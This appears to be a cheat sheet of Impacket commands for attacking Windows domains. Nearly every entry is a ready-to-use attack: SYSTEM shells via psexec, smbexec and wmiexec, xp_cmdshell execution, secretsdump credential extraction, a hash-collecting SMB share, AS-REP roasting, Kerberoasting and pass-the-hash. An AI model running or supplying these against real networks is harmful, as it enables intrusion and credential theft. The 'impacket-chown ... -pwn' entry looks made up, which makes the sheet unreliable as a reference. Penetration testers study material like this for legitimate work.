# Introduction
+ Impacket is a pure-Python collection for crafting and parsing low-level Windows protocols: SMB, MSRPC, Kerberos, LDAP, MS-SQL.
+ The per-script CLI (script.py) style is `tool.py domain/user:pass@target` — one-liners that replace whole GUI workflows.
+ Kali ships the whole family as `impacket-*` commands; on other systems run from the cloned repo (`examples/` dir) or pip install.

# Commands
1. **PSEXEC-style remote shell as SYSTEM (uploads a service binary via SMB):**
```bash
$ impacket-psexec 'CORP/user:Passw0rd!@192.168.1.10'
$ impacket-psexec -hashes ':31d6cfe0d16ae931b73c59d7e0c089c0' corp/admin@192.168.1.10
```

2. **Silent / low-noise SMB command execution (service-based, no upload):**
```bash
$ impacket-smbexec 'CORP/user:Passw0rd!@192.168.1.10'
```

3. **WMI-based shell (often less detected than psexec):**
```bash
$ impacket-wmiexec 'CORP/user:Passw0rd!@192.168.1.10'
```

4. **Talk to an MSSQL server (executes xp_cmdshell for commands):**
```bash
$ impacket-mssqlclient 'CORP/sa:Sapass123@192.168.1.5'
>> xp_cmdshell whoami
```

5. **Dump all secrets from a Domain Controller or a local hive:**
```bash
$ impacket-secretsdump 'CORP/user:Passw0rd!@192.168.1.5'
$ impacket-secretsdump -system SYSTEM -sam SAM LOCAL
```

6. **Host a share internally (to collect hashes or drop files):**
```bash
$ impacket-smbserver SHARE /opt/share -smb2support
```

7. **AS-REP Roast — users who do not require Kerberos preauth:**
```bash
$ impacket-GetNPUsers 'CORP/' -usersfile users.txt -no-pass -dc-ip 192.168.1.5
```

8. **Kerberoasting — request TGS for every SPN and crack offline:**
```bash
$ impacket-GetUserSPNs 'CORP/user:Passw0rd!' -dc-ip 192.168.1.5 -request
```

9. **Quick extras — ACL editing and ticket requests:**
```bash
$ impacket-chown 'CORP/user:Passw0rd!' 'CORP/targetuser' -action write -pwn
$ impacket-getST -k -no-pass 'CORP/spn_user' -spn 'CIFS/dc.corp.local'
```

## Notes
+ On Kali: `apt install python3-impacket` (or run scripts from the impacket GitHub examples dir).
+ On Arch: `sudo pacman -S python-impacket` exists in the official repos; otherwise install via AUR / `pip install impacket`.
+ `ntlmrelayx.py` and `GetADUsers.py`, `lookupsid.py` are other heavily used scripts from the same suite.
+ Pass-the-hash syntax is `-hashes 'LM:NT'` and `-k` selects Kerberos auth.
